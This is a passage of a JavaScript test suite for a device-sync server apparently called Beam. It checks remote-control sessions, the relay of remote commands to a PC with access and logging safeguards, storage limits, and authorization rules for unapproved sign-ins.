    await status(pc, { locked: true });
    d = await dev('rcdesk00001');
    assert.deepEqual([d.can.remoteControl, d.status.locked], [false, true], 'not while it is locked');
    await status(pc, { locked: false, remoteControl: false });
    assert.equal((await dev('rcdesk00001')).can.remoteControl, false, 'switched off');
    const old = app(t.K, 'rcold000001', 'Old PC', 'windows', { ...from('100.64.91.9'), 'X-Beam-App-Version': '1.5.0', 'X-Beam-Profile': 'f6f6f6f6f6f6f6f6' });
    await s.req('GET', '/api/me', { headers: old });
    await status(old, { remoteControl: true });
    await status(phone, { remoteControl: true });
    assert.equal((await dev('rcold000001')).can.remoteControl, false, 'a 1.5 app');
    assert.equal((await dev('rcphone0001')).can.remoteControl, false, 'not a Windows PC');
    // The switch reported by a request that isn't the app itself (no X-Beam-Profile) doesn't tie remote control to it.
    const noProfile = app(t.K, 'rcnoprof001', 'Bare PC', 'windows', { ...from('100.64.91.8'), 'X-Beam-App-Version': '1.6.0' });
    await s.req('GET', '/api/me', { headers: noProfile });
    await status(noProfile, { remoteControl: true });
    assert.equal((await dev('rcnoprof001')).can.remoteControl, false, 'not tied to its app');
    assert.ok((await s.req('GET', '/api/info', { headers: t.laptop })).json.features.includes('remote-control'));
    assert.match(s.out, /Desktop allows remote control now/);
    assert.match(s.out, /Desktop no longer allows remote control/);
    assert.match(s.out, /Bare PC turned on "Allow remote control" without X-Beam-Profile: it can't be controlled/);
  } finally { await t.stop(); }
});

test('1.6 Remote control: a whole session between two devices; its events reach only them; rc-sessions reaches everyone', async () => {
  const t = await rcSetup('rc-life');
  try {
    const { s, pc, laptop, phone, status, rc, start } = t;
    await status(pc, { remoteControl: true, locked: false });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    const phoneEv = await openEvents(s.port, phone, '/api/events?mode=background');
    const watch = await openEvents(s.port, t.other); // foreground: sees rc-sessions at once
    for (const e of [pcEv, lapEv, phoneEv, watch]) await e.wait('hello');
    await sleep(400);
    const phoneBefore = phoneEv.events.length;
    let r = await start(laptop);
    assert.equal(r.status, 201, r.body);
    assert.equal(r.headers['cache-control'], 'no-store');
    const id = r.json.id;
    assert.match(id, /^[a-f0-9]{16}$/);
    assert.deepEqual(r.json.host, { id: 'rcdesk00001', name: 'Desktop', ip4: RC_NET.pc.ip4, ip6: RC_NET.pc.ip6 });
    assert.deepEqual(r.json.you, { ip4: RC_NET.laptop.ip4, ip6: RC_NET.laptop.ip6 });
    const asked = (await pcEv.wait('rc-request', d => d.id === id, 1000)).data;
    assert.ok(asked.at > 0);
    assert.deepEqual({ ...asked, at: 0 }, {
      id, from: 'rclaptop001', by: 'Robin Laptop', at: 0,
      viewer: { ip: RC_NET.laptop.ip4, ip4: RC_NET.laptop.ip4, ip6: RC_NET.laptop.ip6, node: 'robin-laptop', user: RC_USER, platform: 'windows' },
    });
    let list = await rc('GET', 'sessions', phone);
    assert.equal(list.headers['cache-control'], 'no-store');
    assert.deepEqual(list.json.sessions.map(x => [x.id, x.host, x.viewer, x.state]), [[id, 'rcdesk00001', 'rclaptop001', 'requested']]);
    await watch.wait('rc-sessions', d => d.sessions.some(x => x.id === id), 1500);
    // The PC accepts (its first lease), offers; the viewer answers; candidates go both ways, each only to the other.
    r = await rc('POST', `sessions/${id}/lease`, pc);
    assert.deepEqual([r.status, r.json, r.headers['cache-control']], [200, { ok: true }, 'no-store']);
    assert.equal((await rc('GET', 'sessions', phone)).json.sessions[0].state, 'live');
    assert.equal((await rc('POST', `sessions/${id}/signal`, pc, { kind: 'offer', sdp: 'v=0 the offer' })).status, 204);
    assert.deepEqual((await lapEv.wait('rc-signal', d => d.kind === 'offer', 1000)).data, { id, from: 'rcdesk00001', kind: 'offer', sdp: 'v=0 the offer' });
    assert.equal((await rc('POST', `sessions/${id}/signal`, laptop, { kind: 'answer', sdp: 'v=0 the answer' })).status, 204);
    assert.deepEqual((await pcEv.wait('rc-signal', d => d.kind === 'answer', 1000)).data, { id, from: 'rclaptop001', kind: 'answer', sdp: 'v=0 the answer' });
    const cand = { candidate: 'candidate:1 1 udp 2122260223 4f1c.local 54321 typ host', sdpMid: '0', sdpMLineIndex: 0, usernameFragment: 'abcd', extra: 'dropped' };
    assert.equal((await rc('POST', `sessions/${id}/signal`, laptop, { kind: 'candidates', candidates: [cand] })).status, 204);
    assert.deepEqual((await pcEv.wait('rc-signal', d => d.kind === 'candidates', 1000)).data.candidates,
      [{ candidate: cand.candidate, sdpMid: '0', sdpMLineIndex: 0, usernameFragment: 'abcd' }]);
    assert.equal((await rc('POST', `sessions/${id}/signal`, pc, { kind: 'candidates', candidates: [{ candidate: '' }] })).status, 204, 'end of candidates');
    assert.deepEqual((await lapEv.wait('rc-signal', d => d.kind === 'candidates', 1000)).data.candidates, [{ candidate: '', sdpMid: null, sdpMLineIndex: null }]);
    assert.equal((await rc('POST', `sessions/${id}/signal`, laptop, { kind: 'restart' })).status, 204);
    assert.deepEqual((await pcEv.wait('rc-signal', d => d.kind === 'restart', 1000)).data, { id, from: 'rclaptop001', kind: 'restart' });
    // Nobody else heard any of it: the phone's background stream wasn't even written to.
    await sleep(300);
    assert.equal(phoneEv.events.length, phoneBefore, 'the phone (no party) got nothing');
    assert.ok(!lapEv.events.some(e => e.event === 'rc-request'), 'the request went to the PC only');
    assert.ok(!watch.events.some(e => /^rc-(request|signal|end)$/.test(e.event)), 'nor to anyone else');
    // The viewer stops: both hear rc-end at once; the PC's next lease gets 410.
    assert.equal((await rc('POST', `sessions/${id}/end`, laptop, { reason: 'stopped' })).status, 204);
    for (const e of [pcEv, lapEv]) {
      assert.deepEqual((await e.wait('rc-end', d => d.id === id, 1000)).data, { id, reason: 'stopped', from: 'rclaptop001', by: 'Robin Laptop' });
    }
    r = await rc('POST', `sessions/${id}/lease`, pc);
    assert.deepEqual([r.status, r.json.reason], [410, 'stopped']);
    assert.equal((await rc('POST', `sessions/${id}/signal`, pc, { kind: 'restart' })).status, 410);
    assert.equal((await rc('POST', `sessions/${id}/end`, pc)).status, 204, 'ending it twice is fine');
    assert.deepEqual((await rc('GET', 'sessions', phone)).json.sessions, []);
    await watch.wait('rc-sessions', d => d.sessions.length === 0, 1500);
    assert.ok(!phoneEv.events.some(e => e.event.startsWith('rc-')), 'held on a background stream (not urgent for the phone)');
    assert.match(s.out, /Desktop's remote control is tied to its Beam app on desk \(100\.64\.91\.1\)/);
    assert.match(s.out, /Robin Laptop asked to control Desktop \(from robin-laptop, 100\.64\.91\.2, robin@example\.com\)/);
    assert.match(s.out, /Robin Laptop is controlling Desktop/);
    assert.match(s.out, /Robin Laptop stopped controlling Desktop after \d+ s \(stopped, by Robin Laptop\)/);
    const metrics = (await s.req('GET', '/api/metrics', { headers: laptop })).json.rc;
    assert.deepEqual([metrics.sessions, metrics.started, metrics.ended.stopped], [0, 1, 1]);
    for (const e of [pcEv, lapEv, phoneEv, watch]) e.close();
  } finally { await t.stop(); }
});

test('2026-11-05 review, round B: a sign-in that isn’t approved changes only its own texts and can’t delete everything', async () => {
  const ts = await fakeTailscale({ whois: {
    '100.64.32.10': { login: 'alice@example.com', node: 'alice-laptop' },
    '100.64.32.11': { login: 'alice@example.com', node: 'alice-tablet' },
  } });
  const s = await startServer('review1105b', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    let r = await post(s, '/api/autopair', { client: 'app', name: 'Alice laptop', platform: 'windows' }, viaServe('100.64.32.10', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const laptop = app(r.json.key, r.json.you);
    r = await post(s, '/api/autopair', { client: 'app', name: 'Alice tablet', platform: 'android' }, viaServe('100.64.32.11', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const tablet = app(r.json.key, r.json.you, 'Alice tablet', 'android'); // (not approved)
    const link = await sendText(s, laptop, 'https://example.com/pay/0001');
    r = await s.req('PATCH', `/api/items/${link.id}`, { headers: json(tablet), body: JSON.stringify({ text: 'https://example.net/pay/0001' }) });
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted'], 'another device’s words: no');
    assert.equal((await s.req('GET', `/api/items/${link.id}`, { headers: laptop })).json.text, 'https://example.com/pay/0001');
    r = await s.req('PATCH', `/api/items/${link.id}`, { headers: json(tablet), body: JSON.stringify({ pinned: true }) });
    assert.equal(r.status, 200, 'pinning is still open');
    const own = await sendText(s, tablet, 'see you at 6');
    r = await s.req('PATCH', `/api/items/${own.id}`, { headers: json(tablet), body: JSON.stringify({ text: 'see you at 7' }) });
    assert.equal(r.status, 200, 'its own words: yes');
    r = await s.req('PATCH', `/api/items/${own.id}`, { headers: json(laptop), body: JSON.stringify({ text: 'see you at 8' }) });
    assert.equal(r.status, 200, 'an approved sign-in: yes');
    r = await s.req('DELETE', '/api/items', { headers: tablet });
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted'], 'Delete all: not from a sign-in that isn’t approved');
    assert.equal((await s.req('GET', '/api/items', { headers: laptop })).json.items.length, 2);
    r = await s.req('DELETE', '/api/items', { headers: laptop });
    assert.deepEqual([r.status, r.json.deleted], [200, 2]);
  } finally { await s.stop(); await ts.close(); }
});

test('2026-11-05 review, round E (Beam 1.30.2): a text sent again with its nonce is the first one, an ack of many is one log line, a forward that shares a file counts once, a full limit says what holds it, an upload of unknown length stops at the room there is, one finished just before a stop is kept', async () => {
  const s = await startServer('review1105e', 8791, { env: { BEAM_MAX_STORAGE_GB: String(1 / 1024) } }); // (a 1 MB limit)
  try {
    const K = s.key;
    const desk = app(K, 'desk00000e01', 'Desk');
    const shelf = app(K, 'shelf0000e01', 'Shelf PC');
    await s.req('GET', '/api/me', { headers: shelf });

    // The same text with the same nonce (its answer was lost): the first item again, not a second one.
    let r = await post(s, '/api/text', { text: 'on my way', nonce: 'w0123456789a' }, desk);
    assert.equal(r.status, 201, r.body);
    const first = r.json.id;
    r = await post(s, '/api/text', { text: 'on my way', nonce: 'w0123456789a' }, desk);
    assert.deepEqual([r.status, r.json.id], [200, first], 'the first one again');
    r = await post(s, '/api/text', { text: 'on my way' }, desk);
    assert.equal(r.status, 201, 'without a nonce: a text of its own');
    r = await post(s, '/api/text', { text: 'on my way', nonce: 'w0123456789a' }, shelf);
    assert.equal(r.status, 201, 'another device’s nonce is its own');
    assert.equal((await s.req('GET', '/api/items', { headers: desk })).json.items.filter(i => i.text === 'on my way').length, 3);

    // An ack of many: one line in the log, not one per item.
    const texts = [];
    for (let i = 0; i < 5; i++) texts.push((await sendText(s, desk, `note ${i}`, ['shelf0000e01'])).id);
    r = await post(s, '/api/items/ack', { ids: texts }, shelf);
    assert.equal(r.status, 200, r.body);
    await waitFor(() => /Delivered 5 items to Shelf PC/.test(s.out), 3000);
    assert.ok(!texts.some(id => s.out.includes(`Delivered [${id.slice(0, 6)}`)), 'no line per item');

    // A file and two forwards of it (hard links: the same bytes) count once against the 1 MB limit...
    const photo = await upload(s, desk, 'photo.jpg', Buffer.alloc(600 * 1024, 3), { to: ['shelf0000e01'] });
    for (let i = 0; i < 2; i++) {
      r = await post(s, `/api/items/${photo.id}/forward`, { to: ['shelf0000e01'] }, desk);
      assert.equal(r.status, 201, r.body);
    }
    const more = await upload(s, desk, 'more.bin', Buffer.alloc(200 * 1024, 4), { to: ['shelf0000e01'] });
    assert.ok(more.id, 'room left: the forwards took none');
    // ...and a full limit says what holds it (everything waits for Shelf PC).
    const init = await post(s, '/api/uploads', { name: 'too much.bin', size: 400 * 1024, to: ['shelf0000e01'] }, desk);
    assert.equal(init.status, 507, init.body);
    assert.match(init.json.error, /storage limit \(1\.0 MB\) is full: 8\d\d KB waits for Shelf PC\. Delete or unpin some items\./);

    // An upload of unknown length (chunked) stops at the room there is: 507, nothing kept.
    const chunked = await new Promise((resolve, reject) => {
      const req = http.request({ host: '127.0.0.1', port: s.port, method: 'PUT', path: '/api/file?name=stream.bin', headers: { ...desk, 'Content-Type': 'application/octet-stream' } }, res => {
        let body = '';
        res.on('data', d => { body += d; });
        res.on('end', () => resolve({ status: res.statusCode, body }));
      });
      req.on('error', reject);
      const piece = Buffer.alloc(64 * 1024, 5);
      let sent = 0;
      const pump = () => { while (sent < 16) { sent++; if (!req.write(piece)) return void req.once('drain', pump); } req.end(); };
      pump();
    }).catch(err => ({ status: 0, body: err.message }));
    assert.ok(chunked.status === 507 || chunked.status === 0, `refused (${chunked.status} ${chunked.body})`);
    await sleep(300);
    assert.ok(!(await s.req('GET', '/api/items', { headers: desk })).json.items.some(i => i.name === 'stream.bin'), 'nothing kept');

    // An upload renamed into files/ just before Beam stopped (its item not kept yet): its item at the next start.
    const pending = await post(s, '/api/uploads', { name: 'last one.txt', size: 5, to: ['shelf0000e01'] }, shelf);
    assert.equal(pending.status, 201, pending.body);
    await s.stop();
    fs.writeFileSync(path.join(s.data, 'files', pending.json.id), 'hello');
    fs.rmSync(path.join(s.data, 'uploads', `${pending.json.id}.part`), { force: true });
    const again = await startServer('review1105e', 8791, { keep: true, env: { BEAM_MAX_STORAGE_GB: String(1 / 1024) } });
    try {
      const it = (await again.req('GET', `/api/items/${pending.json.id}`, { headers: desk })).json;
      assert.deepEqual([it.name, it.size], ['last one.txt', 5], 'an item, not an upload from 0');
      assert.equal((await again.req('GET', `/api/uploads/${pending.json.id}`, { headers: shelf })).status, 404, 'no upload left');
      assert.match(again.out, /had finished just before Beam stopped: it's an item now/);
    } finally { await again.stop(); }
  } finally { await s.stop(); }
});

test('2026-11-05 review, round E: a GitHub app’s chosen file with a version in its name is found again in the next release', () => {
  const appsLib = require(path.join(ROOT, 'lib', 'apps.js'));
  const asset = name => ({ name, browser_download_url: `https://github.com/o/tool/releases/download/x/${name}` });
  const next = { tag_name: 'v1.2.4', assets: [asset('Tool-1.2.4-win64.zip'), asset('Tool-1.2.4-linux.tar.gz'), asset('Tool-Setup-1.2.4.exe')] };
  assert.equal(appsLib.pickAsset(next, 'tool', 'Tool-1.2.3-win64.zip').asset?.name, 'Tool-1.2.4-win64.zip');
  assert.equal(appsLib.pickAsset(next, 'tool', 'Tool-Setup-1.2.3.exe').asset?.name, 'Tool-Setup-1.2.4.exe');
  assert.equal(appsLib.pickAsset(next, 'tool', 'Other-1.0.zip').asset, null, 'another file: none, as before');
  const two = { assets: [asset('Tool-2.0-a.zip'), asset('Tool-2.1-a.zip')] };
  assert.equal(appsLib.pickAsset(two, 'tool', 'Tool-1.0-a.zip').asset, null, 'two that look the same: none (never a guess)');
});

// (1.32) A command's own stream: the answer to POST /api/devices/{id}/commands (or GET /api/commands/{run}); events[]
// fills as they arrive. Not 200: { status, json } at once.
function openCommand(port, headers, route, body) {
  return new Promise((resolve, reject) => {
    const events = [];
    let ended = false;
    const r = http.request({ host: '127.0.0.1', port, method: body === undefined ? 'GET' : 'POST', path: route, headers: body === undefined ? headers : json(headers), agent: false }, res => {
      if (res.statusCode !== 200) {
        let text = '';
        res.on('data', d => { text += d; });
        res.on('end', () => { let j = null; try { j = JSON.parse(text); } catch {} resolve({ status: res.statusCode, json: j, events }); });
        return;
      }
      let buf = '';
      res.setEncoding('utf8');
      res.on('data', d => {
        buf += d;
        let i;
        while ((i = buf.indexOf('\n\n')) >= 0) {
          const block = buf.slice(0, i);
          buf = buf.slice(i + 2);
          const lines = block.split('\n');
          const event = lines.find(l => l.startsWith('event: '))?.slice(7);
          const data = lines.find(l => l.startsWith('data: '))?.slice(6);
          if (event) events.push({ event, data: data ? JSON.parse(data) : null });
          else if (block.startsWith(': ping')) events.push({ event: 'ping', data: null });
        }
      });
      res.on('end', () => { ended = true; });
      res.on('close', () => { ended = true; });
      resolve({
        status: 200, headers: res.headers, events, get ended() { return ended; }, close: () => r.destroy(),
        wait: (name, pred = () => true, ms = 5000) => waitFor(() => events.find(e => e.event === name && pred(e.data)), ms),
        last: () => events.filter(e => e.event !== 'ping').at(-1),
      });
    });
    r.on('error', e => (e.code === 'ECONNRESET' ? null : reject(e)));
    r.end(body === undefined ? undefined : JSON.stringify(body));
  });
}

test('1.32 Commands on a PC: only once on at a PC that allows remote control (app 1.25+); the command reaches only that PC, its output only the sign-in that asked; posts sent again count once; nothing of it in the log', async () => {
  const t = await rcSetup('commands');
  try {
    const { s, laptop, phone, status } = t;
    const pc = { ...t.pc, 'X-Beam-App-Version': '1.25.0' };
    const dev = async id => (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === id);
    const out = (h, body) => s.req('POST', '/api/devices/me/commands', { headers: json(h), body: JSON.stringify(body) });
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('commands'));
    assert.equal((await status(pc, { commands: 'yes' })).status, 400);
    assert.equal((await status(pc, { remoteControl: true, locked: false })).status, 204);
    assert.equal((await dev('rcdesk00001')).can.commands, false, 'off until the PC says so');
    let r = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command: 'Get-Date' });
    assert.deepEqual([r.status, r.json.reason], [409, 'off']);
    assert.match(r.json.error, /Commands are off on Desktop/);
    await status(pc, { commands: true });
    assert.deepEqual([(await dev('rcdesk00001')).can.commands, (await dev('rcdesk00001')).status.commands], [true, true]);
    assert.match(s.out, /Desktop runs commands from the devices that may control it now/);
    // Its app isn't connected yet: offline.
    r = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command: 'Get-Date' });
    assert.deepEqual([r.status, r.json.reason], [409, 'offline']);
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const phoneEv = await openEvents(s.port, phone);
    await pcEv.wait('hello');
    await phoneEv.wait('hello');
    // What's asked is checked first.
    for (const [body, why] of [
      [{ shell: 'bash', command: 'ls' }, /Expected/], [{ shell: 'powershell' }, /Expected/], [{ shell: 'powershell', command: '  \n ' }, /empty/],
      [{ shell: 'powershell', command: 'x'.repeat(8001) }, /at most 8000/], [{ shell: 'cmd', command: 'dir\ncd ..' }, /one line/],
    ]) {
      r = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', body);
      assert.equal(r.status, 400, JSON.stringify(body));
      assert.match(r.json.error, why);
    }
    r = await openCommand(s.port, pc, '/api/devices/rcdesk00001/commands', { shell: 'cmd', command: 'ver' });
    assert.deepEqual([r.status, r.json.reason], [409, 'self']);
    // A whole command: the PC hears it (and only the PC), its word comes back on the asker's own stream.
    const secret = 'Set-Secret -Value "hunter2-not-real"';
    const run = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command: `Get-Date\r\n${secret}` });
    assert.equal(run.status, 200);
    assert.match(run.headers['content-type'], /^text\/event-stream/);
    assert.equal(run.headers['cache-control'], 'no-store, no-transform');
    const start = (await run.wait('start')).data;
    assert.match(start.id, /^[a-f0-9]{16}$/);
    assert.deepEqual({ ...start, at: 0 }, { seq: 1, id: start.id, pc: { id: 'rcdesk00001', name: 'Desktop' }, shell: 'powershell', at: 0 });
    const asked = (await pcEv.wait('command-run', d => d.id === start.id, 1500)).data;
    assert.deepEqual({ ...asked, at: 0 }, {
      id: start.id, from: 'rclaptop001', by: 'Robin Laptop', at: 0, shell: 'powershell', command: `Get-Date\n${secret}`,
      viewer: { ip: RC_NET.laptop.ip4, ip4: RC_NET.laptop.ip4, ip6: RC_NET.laptop.ip6, node: 'robin-laptop', user: RC_USER, platform: 'windows' },
    });
    assert.deepEqual((await out(pc, { id: start.id, seq: 1, running: true })).json, { stop: false });
    await run.wait('running');
    r = await out(pc, { id: start.id, seq: 2, out: [{ s: 'o', t: 'Saturday, 7 November\r\n' }, { s: 'e', t: 'Set-Secret: not recognized\r\n' }, { s: 'o', t: '' }] });
    assert.equal(r.status, 200);
    assert.equal((await out(pc, { id: start.id, seq: 2, out: [{ s: 'o', t: 'again' }] })).status, 200, 'a post sent again');
    assert.equal((await out(pc, { id: start.id, seq: 3, out: [{ s: 'x', t: 'bad' }] })).status, 400);
    assert.equal((await out(pc, { id: start.id, seq: 3, end: { code: 'zero' } })).status, 400);
    assert.equal((await out(phone, { id: start.id, seq: 3, end: { code: 0 } })).status, 404, 'not the PC');
    const elsewhere = { ...pc, 'X-Forwarded-For': RC_NET.other.ip4 };
    assert.deepEqual([(await out(elsewhere, { id: start.id, seq: 3, end: { code: 0 } })).status], [403], 'the PC’s id from another machine');
    assert.equal((await out(pc, { id: start.id, seq: 3, end: { code: 0, ms: 420 } })).status, 200);
    await waitFor(() => run.ended, 2000);
    assert.deepEqual(run.events.filter(e => e.event !== 'ping').map(e => [e.event, e.data.seq]), [['start', 1], ['running', 2], ['out', 3], ['end', 4]]);
    assert.deepEqual(run.events.find(e => e.event === 'out').data.out, [{ s: 'o', t: 'Saturday, 7 November\r\n' }, { s: 'e', t: 'Set-Secret: not recognized\r\n' }]);
    assert.deepEqual(run.last().data, { seq: 4, code: 0, ms: 420 });
    assert.equal((await out(pc, { id: start.id, seq: 4, out: [{ s: 'o', t: 'late' }] })).json.reason, 'gone', 'it ended');
    await sleep(300);
    assert.ok(!phoneEv.events.some(e => /^command/.test(e.event)), 'nobody else heard of it');
    assert.match(s.out, /Robin Laptop runs a PowerShell command on Desktop \(from robin-laptop, 100\.64\.91\.2, robin@example\.com\)/);
    assert.match(s.out, /A command from Robin Laptop on Desktop ended \(exit code 0, [\d.]+ s, \d+ B of output\)/);
    assert.ok(!/Get-Date|hunter2|Saturday|not recognized/.test(s.out), 'the log never has a command or its output');
    assert.ok(!fs.readdirSync(s.data).some(f => /command/i.test(f)), 'nothing kept on disk');
    const m = (await s.req('GET', '/api/metrics', { headers: laptop })).json.commands;
    assert.deepEqual([m.running, m.started, m.ended], [0, 1, 1]);
    // The PC refuses (it isn't on its list there, say): the stream says why.
    const refused = await openCommand(s.port, phone, '/api/devices/rcdesk00001/commands', { shell: 'cmd', command: 'whoami' });
    const id2 = (await refused.wait('start')).data.id;
    await pcEv.wait('command-run', d => d.id === id2 && d.command === 'whoami' && d.viewer.platform === 'android');
    assert.equal((await out(pc, { id: id2, seq: 1, error: 'Pixel isn’t one of the devices that may control this PC', reason: 'not-listed' })).status, 200);
    await waitFor(() => refused.ended, 2000);
    assert.deepEqual(refused.last().data, { seq: 2, error: 'Pixel isn’t one of the devices that may control this PC', reason: 'not-listed' });
    // An old app can't run them; nor once remote control is off there.
    await status({ ...pc, 'X-Beam-App-Version': '1.24.0' }, { commands: true });
    assert.equal((await dev('rcdesk00001')).can.commands, false, 'a 1.24 app');
    await status(pc, { commands: true });
    for (const e of [pcEv, phoneEv]) e.close();
  } finally { await t.stop(); }
});

test('1.32 Commands on a PC: Stop, a watcher that comes back (from where it left), one that doesn’t (stopped after a while), a PC that never answers or goes quiet, four at once, switched off while running', async () => {
  const t = await rcSetup('commands-life');
  try {
    const { s, laptop, phone, status } = t;
    const pc = { ...t.pc, 'X-Beam-App-Version': '1.25.0' };
    const out = (body, h = pc) => s.req('POST', '/api/devices/me/commands', { headers: json(h), body: JSON.stringify(body) });
    await status(pc, { remoteControl: true, locked: false, commands: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    const begin = async (h = laptop, command = 'ping -t 127.0.0.1') => {
      const run = await openCommand(s.port, h, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command });
      assert.equal(run.status, 200, JSON.stringify(run.json));
      run.id = (await run.wait('start')).data.id;
      await pcEv.wait('command-run', d => d.id === run.id, 1500);
      return run;
    };
    // Stop: the PC hears command-stop, its next post says so too; it ends the command as stopped.
    let run = await begin();
    await out({ id: run.id, seq: 1, running: true });
    assert.equal((await s.req('POST', `/api/commands/${run.id}/stop`, { headers: json(phone), body: '{}' })).status, 404, 'not the sign-in that started it');
    assert.equal((await s.req('POST', `/api/commands/${run.id}/stop`, { headers: json(laptop), body: '{}' })).status, 202);
    await pcEv.wait('command-stop', d => d.id === run.id, 1500);
    assert.deepEqual((await out({ id: run.id, seq: 2, out: [{ s: 'o', t: 'Reply from 127.0.0.1\r\n' }] })).json, { stop: true });
    await out({ id: run.id, seq: 3, end: { code: -1, stopped: true } });
    await waitFor(() => run.ended, 2000);
    assert.deepEqual({ ...run.last().data, ms: 0 }, { seq: 4, code: -1, ms: 0, stopped: true });
    assert.match(s.out, /A command from Robin Laptop on Desktop was stopped \(exit code -1/);
    // The watcher's connection drops: it comes back for what came meanwhile, from where it left off.
    run = await begin();
    await out({ id: run.id, seq: 1, running: true });
    const seen = (await run.wait('running')).data.seq;
    run.close();
    await sleep(200);
    await out({ id: run.id, seq: 2, out: [{ s: 'o', t: 'one\n' }] });
    await out({ id: run.id, seq: 3, out: [{ s: 'e', t: 'two\n' }] });
    assert.equal((await openCommand(s.port, phone, `/api/commands/${run.id}?from=${seen}`)).status, 404, 'only the sign-in that started it');
    let back = await openCommand(s.port, laptop, `/api/commands/${run.id}?from=${seen}`);
    assert.equal(back.status, 200);
    await back.wait('out', d => d.out[0].t === 'two\n');
    assert.deepEqual(back.events.filter(e => e.event === 'out').map(e => e.data.out[0].t), ['one\n', 'two\n'], 'nothing it had already');
    await out({ id: run.id, seq: 4, end: { code: 0 } });
    await waitFor(() => back.ended, 2000);
    assert.equal(back.last().event, 'end');
    back = await openCommand(s.port, laptop, `/api/commands/${run.id}?from=0`);
    await waitFor(() => back.ended, 2000);
    assert.deepEqual(back.events.map(e => e.event), ['start', 'running', 'out', 'out', 'end'], 'an ended one is replayed whole for a while');
    // Nobody comes back: after a while (3 s in tests) the PC is told to stop it.
    run = await begin();
    await out({ id: run.id, seq: 1, running: true });
    run.close();
    await pcEv.wait('command-stop', d => d.id === run.id, 6000);
    assert.match(s.out, /is being stopped: nothing watched its output for 3 s/);
    await out({ id: run.id, seq: 2, end: { code: 1, stopped: true } });
    // A PC that never takes it (3 s in tests), and one that goes quiet (4 s).
    run = await begin();
    await run.wait('end', d => d.reason === 'no-answer', 6000);
    assert.match(run.last().data.error, /Desktop didn’t take the command/);
    run = await begin();
    await out({ id: run.id, seq: 1, running: true });
    await run.wait('end', d => d.reason === 'lost', 8000);
    assert.equal((await out({ id: run.id, seq: 2, out: [{ s: 'o', t: 'too late' }] })).json.reason, 'gone');
    // Four at once on one PC, then 429; switching commands off there ends them all.
    const four = [];
    for (let i = 0; i < 4; i++) four.push(await begin(i % 2 ? phone : laptop));
    for (const r of four) await out({ id: r.id, seq: 1, running: true });
    const fifth = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', { shell: 'cmd', command: 'ver' });
    assert.deepEqual([fifth.status, fifth.json.reason], [429, 'busy']);
    await status(pc, { commands: false });
    for (const r of four) {
      await waitFor(() => r.ended, 2000);
      assert.deepEqual(r.last().data.reason, 'off');
      await pcEv.wait('command-stop', d => d.id === r.id, 1000);
    }
    assert.match(s.out, /Desktop no longer runs commands/);
    // Remote control off there (from another device: rc/disable) stops them too, and commands go with it.
    await status(pc, { commands: true });
    run = await begin();
    await out({ id: run.id, seq: 1, running: true });
    assert.equal((await t.rc('POST', 'disable', phone, { device: 'rcdesk00001' })).status, 202);
    await status(pc, { remoteControl: false, commands: false });
    await waitFor(() => run.ended, 2000);
    assert.equal(run.last().data.reason, 'off');
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.32 Commands on a PC: an automatic sign-in that isn’t approved runs none; a device removed, or Beam stopping, stops its commands; the stream pings while it waits', async () => {
  const t = await rcSetup('commands-trust', { env: { BEAM_TAILSCALE_OWNERS: RC_USER } });
  try {
    const { s, laptop, status } = t;
    const pc = { ...t.pc, 'X-Beam-App-Version': '1.25.0' };
    const out = body => s.req('POST', '/api/devices/me/commands', { headers: json(pc), body: JSON.stringify(body) });
    await status(pc, { remoteControl: true, locked: false, commands: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    let r = await post(s, '/api/autopair', { client: 'app', name: 'Fresh phone', platform: 'android' }, viaServe(RC_NET.phone.ip4, RC_USER));
    assert.equal(r.status, 200, r.body);
    const fresh = { Authorization: `Bearer ${r.json.key}`, 'X-Beam-Device-Id': r.json.you, 'X-Beam-Platform': 'android', 'X-Beam-Profile': 'e5e5e5e5e5e5e5e5', 'X-Beam-App-Version': '1.6.0', ...from(RC_NET.phone.ip4) };
    r = await openCommand(s.port, fresh, '/api/devices/rcdesk00001/commands', { shell: 'cmd', command: 'ver' });
    assert.deepEqual([r.status, r.json.reason], [403, 'trusted']);
    assert.match(r.json.error, /can’t run commands on PCs until it’s approved/);
    // A removed asker: its command stops.
    const run = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command: 'Start-Sleep 600' });
    const id = (await run.wait('start')).data.id;
    await out({ id, seq: 1, running: true });
    await run.wait('ping', () => true, 3000);
    assert.equal((await s.req('DELETE', '/api/devices/rclaptop001', { headers: t.phone })).status, 204);
    await pcEv.wait('command-stop', d => d.id === id, 2000);
    await waitFor(() => run.ended, 2000);
    assert.equal(run.last().data.reason, 'revoked');
    // Beam stopping ends what still runs, saying so.
    const run2 = await openCommand(s.port, t.phone, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command: 'Start-Sleep 600' });
    const id2 = (await run2.wait('start')).data.id;
    await out({ id: id2, seq: 1, running: true });
    await s.stop();
    await waitFor(() => run2.ended, 3000);
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.33 Alerts inbox: an app’s key (made by a trusted sign-in, shown once); alerts posted the ntfy ways (JSON at the root, text and headers, GET …/trigger, an access token) and as a webhook’s JSON; what pops up and what only lists; mute, snooze, read, a new key, delete, remove; Beam’s own alerts in it; kept across a restart; never in the log', async () => {
  const roomy = `${500 * 1024 ** 3},${1000 * 1024 ** 3}`;
  const s = await startServer('inbox', 8791, { env: { BEAM_TEST_DISK: roomy } });
  try {
    const K = s.key;
